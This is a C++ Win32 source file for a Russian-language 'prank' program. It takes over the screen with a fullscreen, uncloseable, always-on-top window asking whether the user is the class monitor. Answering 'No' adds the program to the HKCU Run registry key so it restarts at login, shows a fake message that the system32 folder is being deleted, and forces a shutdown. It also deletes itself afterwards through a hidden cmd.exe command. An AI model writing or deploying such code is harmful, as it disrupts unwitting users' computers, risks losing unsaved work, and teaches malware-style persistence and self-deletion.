#include "Quest.h"

#define ID_BTN_YES 101
#define ID_BTN_NO  102

static int g_mode = 0;
static HWND g_hBtnYes = NULL;
static HWND g_hBtnNo = NULL;
static bool g_shouldDeleteSelf = false;

static const char* RUN_KEY_PATH = "Software\\Microsoft\\Windows\\CurrentVersion\\Run";
static const char* STATE_KEY_PATH = "Software\\StarostaPrank";
static const char* VALUE_NAME = "StarostaPrank";
static const DWORD MAX_RUNS = 5;

void SetAutoStart(bool enable) {
    HKEY hKey = NULL;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, RUN_KEY_PATH, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        if (enable) {
            char exePath[MAX_PATH] = {};
            GetModuleFileNameA(NULL, exePath, MAX_PATH);
            char quotedPath[MAX_PATH + 4] = {};
            snprintf(quotedPath, sizeof(quotedPath), "\"%s\"", exePath);
            RegSetValueExA(hKey, VALUE_NAME, 0, REG_SZ, (const BYTE*)quotedPath, (DWORD)strlen(quotedPath) + 1);
        }
        else {
            RegDeleteValueA(hKey, VALUE_NAME);
        }
        RegCloseKey(hKey);
    }
}

DWORD GetRemainingRuns() {
    HKEY hKey = NULL;
    DWORD count = 0;
    DWORD size = sizeof(DWORD);
    if (RegOpenKeyExA(HKEY_CURRENT_USER, STATE_KEY_PATH, 0, KEY_QUERY_VALUE, &hKey) == ERROR_SUCCESS) {
        RegQueryValueExA(hKey, "RunsLeft", NULL, NULL, (LPBYTE)&count, &size);
        RegCloseKey(hKey);
    }
    return count;
}

void SetRemainingRuns(DWORD count) {
    if (count == 0) {
        RegDeleteKeyA(HKEY_CURRENT_USER, STATE_KEY_PATH);
        return;
    }
    HKEY hKey = NULL;
    if (RegCreateKeyExA(HKEY_CURRENT_USER, STATE_KEY_PATH, 0, NULL, 0, KEY_SET_VALUE, NULL, &hKey, NULL) == ERROR_SUCCESS) {
        RegSetValueExA(hKey, "RunsLeft", 0, REG_DWORD, (const BYTE*)&count, sizeof(DWORD));
        RegCloseKey(hKey);
    }
}

void CleanupAndScheduleSelfDelete() {
    SetAutoStart(false);
    SetRemainingRuns(0);
    g_shouldDeleteSelf = true;
}

void ExecuteSelfDelete() {
    char exePath[MAX_PATH] = {};
    GetModuleFileNameA(NULL, exePath, MAX_PATH);

    char cmd[MAX_PATH * 2] = {};
    snprintf(cmd, sizeof(cmd), "cmd.exe /c ping 127.0.0.1 -n 2 > nul & del /f /q \"%s\"", exePath);

    STARTUPINFOA si = {};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    PROCESS_INFORMATION pi = {};
    if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
}

void ScheduleShutdown() {
    system("shutdown /s /f /t 5");
}

void AbortShutdown() {
    system("shutdown /a");
}

LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    switch (msg) {
    case WM_CREATE: {
        HFONT hFontBtn = CreateFontA(
            36, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
            DEFAULT_CHARSET, OUT_OUTLINE_PRECIS, CLIP_DEFAULT_PRECIS,
            CLEARTYPE_QUALITY, VARIABLE_PITCH, "Segoe UI"
        );

        g_hBtnYes = CreateWindowExA(
            0, "BUTTON", "Да",
            WS_TABSTOP | WS_VISIBLE | WS_CHILD | BS_PUSHBUTTON,
            0, 0, 220, 80,
            hwnd, (HMENU)ID_BTN_YES,
            ((LPCREATESTRUCT)lParam)->hInstance, NULL
        );

        g_hBtnNo = CreateWindowExA(
            0, "BUTTON", "Нет",
            WS_TABSTOP | WS_VISIBLE | WS_CHILD | BS_PUSHBUTTON,
            0, 0, 220, 80,
            hwnd, (HMENU)ID_BTN_NO,
            ((LPCREATESTRUCT)lParam)->hInstance, NULL
        );

        SendMessageA(g_hBtnYes, WM_SETFONT, (WPARAM)hFontBtn, TRUE);
        SendMessageA(g_hBtnNo, WM_SETFONT, (WPARAM)hFontBtn, TRUE);
        break;
    }

    case WM_SIZE: {
        int width = LOWORD(lParam);
        int height = HIWORD(lParam);

        int btnW = 220;
        int btnH = 80;
        int gap = 40;
        int centerX = width / 2;
        int centerY = height / 2 + 60;

        MoveWindow(g_hBtnYes, centerX - btnW - gap / 2, centerY, btnW, btnH, TRUE);
        MoveWindow(g_hBtnNo, centerX + gap / 2, centerY, btnW, btnH, TRUE);
        break;
    }

    case WM_COMMAND: {
        if (g_mode == 0) {
            if (LOWORD(wParam) == ID_BTN_YES) {
                CleanupAndScheduleSelfDelete();
                MessageBoxA(hwnd, "Отлично, мы запомним", "Информация", MB_OK | MB_ICONINFORMATION);
                DestroyWindow(hwnd);
            }
            else if (LOWORD(wParam) == ID_BTN_NO) {
                DWORD runsLeft = GetRemainingRuns();
                if (runsLeft == 0) {
                    runsLeft = MAX_RUNS;
                }

                runsLeft--;
                if (runsLeft > 0) {
                    SetAutoStart(true);
                    SetRemainingRuns(runsLeft);
                }
                else {
                    CleanupAndScheduleSelfDelete();
                }

                g_mode = 1;
                ShowWindow(g_hBtnYes, SW_HIDE);
                ShowWindow(g_hBtnNo, SW_HIDE);
                InvalidateRect(hwnd, NULL, TRUE);
                UpdateWindow(hwnd);

                ScheduleShutdown();
            }
        }
        break;
    }

    case WM_PAINT: {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hwnd, &ps);

        RECT rect;
        GetClientRect(hwnd, &rect);

        HBRUSH hBrush = CreateSolidBrush(g_mode == 0 ? RGB(24, 28, 36) : RGB(15, 15, 15));
        FillRect(hdc, &rect, hBrush);
        DeleteObject(hBrush);

        SetBkMode(hdc, TRANSPARENT);

        if (g_mode == 0) {
            HFONT hFontTitle = CreateFontA(
                64, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
                DEFAULT_CHARSET, OUT_OUTLINE_PRECIS, CLIP_DEFAULT_PRECIS,
                CLEARTYPE_QUALITY, VARIABLE_PITCH, "Segoe UI"
            );
            HFONT hOldFont = (HFONT)SelectObject(hdc, hFontTitle);
            SetTextColor(hdc, RGB(255, 255, 255));

            RECT textRect = rect;
            textRect.bottom = rect.bottom / 2 + 10;
            DrawTextA(hdc, "Ты староста?", -1, &textRect, DT_CENTER | DT_VCENTER | DT_SINGLELINE);

            SelectObject(hdc, hOldFont);
            DeleteObject(hFontTitle);
        }
        else {
            HFONT hFontPrank = CreateFontA(
                52, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
                DEFAULT_CHARSET, OUT_OUTLINE_PRECIS, CLIP_DEFAULT_PRECIS,
                CLEARTYPE_QUALITY, VARIABLE_PITCH, "Segoe UI"
            );
            HFONT hOldFont = (HFONT)SelectObject(hdc, hFontPrank);
            SetTextColor(hdc, RGB(235, 64, 52));
            DrawTextA(hdc, "Печально, папка system32 удаляется...", -1, &rect, DT_CENTER | DT_VCENTER | DT_SINGLELINE);

            SelectObject(hdc, hOldFont);
            DeleteObject(hFontPrank);
        }

        EndPaint(hwnd, &ps);
        break;
    }

    case WM_KILLFOCUS: {
        SetWindowPos(hwnd, HWND_TOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE | SWP_NOACTIVATE);
        break;
    }

    case WM_CLOSE: {
        return 0;
    }

    case WM_DESTROY: {
        PostQuitMessage(0);
        break;
    }

    default:
        return DefWindowProcA(hwnd, msg, wParam, lParam);
    }
    return 0;
}

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    (void)hPrevInstance;
    (void)lpCmdLine;
    (void)nCmdShow;

    const char* CLASS_NAME = "StarostaPrankWindow";

    WNDCLASSA wc = {};
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInstance;
    wc.lpszClassName = CLASS_NAME;
    wc.hCursor = LoadCursor(NULL, IDC_ARROW);

    RegisterClassA(&wc);

    int screenW = GetSystemMetrics(SM_CXSCREEN);
    int screenH = GetSystemMetrics(SM_CYSCREEN);

    HWND hwnd = CreateWindowExA(
        WS_EX_TOPMOST,
        CLASS_NAME,
        "Проверка",
        WS_POPUP | WS_VISIBLE,
        0, 0, screenW, screenH,
        NULL, NULL, hInstance, NULL
    );

    if (!hwnd) {
        return 0;
    }

    MSG msg = {};
    while (GetMessageA(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessageA(&msg);
    }

    if (g_shouldDeleteSelf) {
        ExecuteSelfDelete();
    }

    return 0;
}